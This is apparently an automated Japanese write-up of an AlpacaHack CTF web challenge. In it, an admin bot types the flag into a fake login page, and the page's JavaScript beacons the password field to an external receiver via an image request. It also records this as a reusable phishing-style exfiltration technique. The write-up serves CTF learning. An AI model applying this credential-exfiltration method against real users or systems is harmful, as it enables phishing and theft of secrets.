# Looks like Alpacahack

| 項目 | 内容 |
| --- | --- |
| 大会 | AlpacaHack Daily |
| 問題番号 | looks-like-alpacahack |
| カテゴリ | web |
| 配点 | 1 |
| 状態 | 解決済み（公式判定で正解: 2026-11-24 12:38 JST） |
| Flag | `⟦answer:alpacahack-daily/looks-like-alpacahack.md#flag⟧` |
| Flag照合 | 公式判定で正解した文字列と一致 |
| タグ | web, admin-bot, phishing, exfiltration |
| 問題URL | https://alpacahack.com/daily/challenges/looks-like-alpacahack |
| METIS run | `a97fb3c8ae4b444f972012fb4fe98136` |

## 概要

Admin bot が title に AlpacaHack を含むページを開くと、input[name=email]/password にフラグを1文字ずつ type する。攻撃者ページ自身が JS で password 入力値を外部 receiver へ送れば良い。

## 解析

bot は任意 URL を開き、title に AlpacaHack を含むページのフォームに FLAG をキー入力する (フィッシングの模倣)。ページは攻撃者制御なので input イベントで値を読める。bot は入力後5秒待つだけで、外部への通信も制限されない。

## 解法

title=AlpacaHack Login、input[name=email] と input[name=password] を持つ HTML を RequestBin 等で配信。input イベントと setInterval で new Image().src=RECEIVER?f=encodeURIComponent(p.value) を送る。/api/report に {url: そのページ} を POST し、receiver に届いた最長の f がフラグ。

## 使用したスクリプト

- [looks-like-alpacahack-solver.py](files/looks-like-a/looks-like-alpacahack-solver.py)

## 学び・再利用できる手法

- admin bot が攻撃者ページ上のフォームに秘密を入力する場合、ページ JS で直接読める
- title チェックなどの条件は単に満たせばよい

- **Bot が攻撃者ページのフォームに入力する秘密を input イベントで窃取**（web）: bot が自分のページの入力欄に秘密を type する設計では、ページ側 JS の input リスナーで値を外部へ beacon する。
  - 適用条件: bot が任意 URL を開き、ページ条件(title など)を満たすと入力する。外部送信が可能。

## METISの記録

- 期間: 2026-11-24 11:59 JST 〜 2026-11-24 12:38 JST
- 使用アクション数: 4（official_flag_submission_browser ×1, read_only_artifact_analysis ×3）
- 判定方式: official_browser_observed

### 提出履歴

| 時刻 | 判定 | 回数 |
| --- | --- | --- |
| 2026-11-24 12:38 JST | correct | 1 |

### 配布ファイル・取得データ

| ファイル | サイズ | SHA-256 |
| --- | --- | --- |
| 00-problem.html | 391,466 | `bd0d964105b5f1cb4ffa9b95888c7538ba56d4c986cf255e8a8e1b8074bad4f0` |
| 01-00-looks-like-alpacahack.tar.gz | 22,305 | `9c2bb192155d35c90403bc5c607d4d252775fc0f21fb44ae144b2f43751eb326` |

<sub>METIS writeup — 更新: 2026-11-24 12:38 JST</sub>
